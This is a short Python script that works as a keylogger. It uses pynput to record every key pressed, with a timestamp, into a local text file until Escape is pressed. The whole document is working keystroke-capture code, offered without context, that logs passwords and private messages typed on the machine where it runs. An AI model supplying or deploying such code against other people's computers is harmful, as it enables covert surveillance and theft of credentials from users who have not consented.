from pynput import keyboard
from datetime import datetime   # <-- import datetime

log_file = "key_log.txt"

def on_press(key):
    time_stamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")  # format timestamp
    try:
        with open(log_file, "a") as f:
            f.write(f"{time_stamp} - {key.char}\n")
    except AttributeError:
        with open(log_file, "a") as f:
            f.write(f"{time_stamp} - [{key}]\n")

def on_release(key):
    if key == keyboard.Key.esc:
        return False

with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()